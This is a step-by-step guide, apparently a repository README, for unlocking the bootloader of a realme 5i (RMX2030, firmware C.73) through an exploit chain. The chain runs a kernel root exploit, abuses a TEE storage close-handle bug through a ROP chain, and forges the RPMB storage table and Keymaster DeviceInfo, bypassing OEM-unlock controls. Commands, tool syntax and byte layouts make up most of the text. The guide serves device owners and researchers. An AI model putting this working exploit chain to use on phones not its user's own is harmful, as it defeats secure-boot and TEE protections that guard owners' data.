# Step-by-step: unlock the bootloader of realme 5i RMX2030 on C.73

> **Read [WRITEUP.md](WRITEUP.md) first.** This modifies TEE storage in RPMB.
> Have a full backup of the critical partitions and a way to recover from a
> brick. Tested only on `RMX2030EX_11_C.73`. Everything below assumes you own
> the phone and accept the risk.

## Prerequisites

- realme 5i RMX2030 on stock **RMX2030EX_11_C.73** (Android 10, realme UI 1.0),
  bootloader locked, OEM unlocking not needed (the exploit bypasses it).
- Linux host with `adb`, `aarch64-linux-gnu-gcc` (static libc), Python 3.
- Files built from `tools/`: `ghost_v6`, `gmph2`, `segv`, `stor_tool14`,
  `stor_tool16`.
- `cryptoeng_raw.img` (111,195 bytes on C.73) reconstructed from your own
  device's `cryptoeng.mdt` + `cryptoeng.b00..b07` split TA image (proprietary,
  not shipped here). Put it at `/data/local/tmp/cryptoeng_raw.img`.
- Backup of all user data (`adb backup` is not enough; copy `/sdcard` while you
  still can). Unlocking wipes data anyway.

## 0. Backups (do this before anything else)

You need temporary root first (step 1) to read block devices. After you get
`/dev/rcmd`, dump at least:

```
abl xbl xbl_config vbmeta frp devinfo oppo_sec opporeserve1 opporeserve2
opporeserve3 persist misc boot dtbo recovery modemst1 modemst2 fsg fsc
secdata storsec limits uefivarstore uefisecapp metadata imagefv toolsfv
cateloader
```

Example (root command sent to `/dev/rcmd`):

```
P=$(readlink -f /dev/block/by-name/abl); dd if=$P of=/dev/bk_abl.img bs=1M
```

Then `adb pull /dev/bk_*.img` and store a copy off-device. Save the original
QSEE storage table too once you can read it (which you can do with the tools in
step 3; see `tools/reference/newtable.bin` for the exact layout).

## 1. Temporary root (GhostLock port)

Push the three files and run them. Note the `cat` warm-up (UMH has no fscrypt
keyring, see WRITEUP):

```bash
adb push ghost_v6 gmph2 segv /data/local/tmp/
adb shell 'chmod 755 /data/local/tmp/ghost_v6 /data/local/tmp/gmph2 /data/local/tmp/segv'
adb shell 'cat /data/local/tmp/gmph2 >/dev/null; cat /data/local/tmp/segv >/dev/null; cat /data/local/tmp/ghost_v6 >/dev/null'
adb shell 'GHOSTLOCK_LOG=/data/local/tmp/ghost_run.log /data/local/tmp/ghost_v6'
adb shell 'ls -l /dev/rcmd /dev/rout; tail -5 /data/local/tmp/ghost_run.log'
```

Expected: `ghost done root_child_done=1`, `/dev/rcmd` exists. Verify root by
sending a command through the daemon:

```bash
b64=$(printf 'id; echo OK' | base64 -w0)
adb shell "echo $b64 | base64 -d > /dev/rcmd"; sleep 2
adb shell 'cat /dev/rout'          # uid=0(root) ... context=u:r:kernel:s0
```

If the phone hangs or reboots, just reboot and retry; `ghost_v6` is
probabilistic because the KASLR leak is racy.

## 2. Read the storage table (sanity check)

After root is up, copy `stor_tool14`, `stor_tool16` and `cryptoeng_raw.img` to
`/data/local/tmp/`, `cat` them from a normal shell (page cache for UMH? not
needed for direct execution, but makes behaviour deterministic after reboots),
and verify the original table can be opened/read:

```bash
# from root shell via /dev/rcmd:
cd /data/local/tmp
./stor_tool14 open <any_cryptoeng_partition_id>   # e.g. 0xff03
```

The tool loads the signed `cryptoeng` TA from `/data/local/tmp/cryptoeng_raw.img`
under its internal name and uses the TA decrypt command `0x1775` to derive the
TA slide and shared-buffer base. If it prints `LOAD_APP ok` and `mode=...` you
are good. `stor_tool14` syntax:

```
stor_tool14 open <partid>
stor_tool14 devinfo
stor_tool14 add <id> <size>
stor_tool14 readp  <partid> <lba> <count> [outfile]
stor_tool14 writep <partid> <lba> <count> <infile>
stor_tool14 wread  <partid> <lba> <count> <addr>
stor_tool14 readto <partid> <lba> <count> <addr>
stor_tool14 wreadoff/readtooff <partid> <lba> <count> <offset>   # relative to slide+0x10000
stor_tool14 read/write/xwrite <handle> <lba> <count> [file]     # raw handle mode
```

Sanity check: dump the RPMB blocks of the storage table (sectors 0..3) with
`stor_tool14 readp <partid_with_start_0?>` or check with the original table tool
— just confirm the magic is `PTBL`. The exploit will make its own writer.

## 3. Overwrite the QSEE storage table (close-handle bug)

The storage table is the first 2048 bytes of the QSEE storage area in RPMB.
Normally partitions cannot overlap, but closing an open handle through the
cmnlib `qsee_stor_remove_client` routine (called from our TA ROP chain) removes
entries. In the tested run the table originally had 13? entries; the last two
were removed, then a new partition was added with `start=0`:

```bash
# from root shell via /dev/rcmd:
cd /data/local/tmp
./stor_tool16 closep 0x54534554    # zeros the last entry (count stays)
./stor_tool16 closep 0x54455354    # count drops by one, used=0xbd; entry 11 zeroed
./stor_tool14 add 0x4f564c50 4     # new entry at start=0, size=4, ACL cryptoeng
```

`stor_tool16` calls cmnlib at `cmnlib_base + 0x1ca31`. The cmnlib base is
randomized on every boot (`0x3c60d000` during the tested boot); read the
`qsee_stor_device_init` GOT/PLT pointer from the TA image and adjust the
constant in `stor_tool16.c` for your boot, or rebuild with the right base.
Check the process output (`clients_handle=...`, `mode=closep`) and verify that
`add` produced an entry with `start=0, size=4` — this is now a partition that
covers the storage table itself (sectors 0..3 = 2048 bytes = 8 raw RPMB blocks
of 256 B).

Now write the forged table. Generate it from a readback of the original table
(or use `tools/reference/newtable.bin` as a layout reference for C.73):

```
offset 0x00  "PTBL" (LE u32 0x4c425450)
offset 0x04  0x00010200
offset 0x08  0x000000bd
offset 0x0c  count = 12
0x10..       12 x { u32 id, u16 start, u16 size, u8 acl[8] }
```

Keep entries 0..10 from the original table and replace entry 11 with:

```
id    0x4b4d4449   ("IDMK" / alias)
start 12           (KMTB starts at sector 12)
size  8            (8 sectors = 4096 B = Keymaster DeviceInfo)
acl   b9d74f0aa7e3e753  (SHA256("cryptoeng")[0:8])
```

Write it and verify the raw RPMB contents:

```bash
./stor_tool14 writep 0x4f564c50 0 4 /data/local/tmp/newtable.bin
# read raw RPMB blocks 0..7 and compare with newtable.bin (optional, via rpmb_dump)
```

## 4. Reboot, patch DeviceInfo, reboot again

```bash
adb reboot
```

After the phone boots (still green/locked at this point — ABL rewrites the
DeviceInfo once), redo step 1 (temporary root) and read the alias partition.
Keep `cryptoeng_raw.img` and `stor_tool14` on the phone across the reboot.

```bash
# from root shell via /dev/rcmd:
cd /data/local/tmp
./stor_tool14 readp 0x4b4d4449 0 4 /dev/di0.bin   # 2048 bytes
# pull /dev/di0.bin to the host, verify offset 0 = "ANDROID-BOOT!"
# set byte 0x0d = 0x01 and byte 0x0e = 0x01
./stor_tool14 writep 0x4b4d4449 0 4 /data/local/tmp/di0_patched.bin
./stor_tool14 readp 0x4b4d4449 0 4 /dev/di0_v.bin # verify identical to patched
```

Then reboot. The phone will enter ColorOS recovery mode ("Format data") —
this is the normal post-unlock data format requirement. Use **Format data**,
confirm the verification code shown on screen, let it finish, then reboot.
After setup, ADB returns; verify:

```bash
adb shell getprop ro.boot.verifiedbootstate   # orange
adb shell getprop ro.boot.flash.locked        # 0
adb shell getprop ro.boot.vbmeta.device_state # unlocked
adb shell getprop ro.boot.veritymode          # enforcing
adb shell getprop ro.build.version.release    # 10
adb shell getprop ro.build.display.id         # RMX2030EX_11_C.73
```

If the flags did not stick, repeat section 4 (write `0x0d`/`0x0e` again and
reboot). If the bootloader still reports green, re-check section 3 (the alias
entry / ACL / table header) — do not try writing `devinfo` or anything else.

## 5. Next step

Proceed to [CRDROID.md](CRDROID.md). Do not wipe the QSEE storage table now;
leave `newtable.bin` in place (it is needed for later boots to read the TEE
storage, and the original entries 0..10 are preserved).
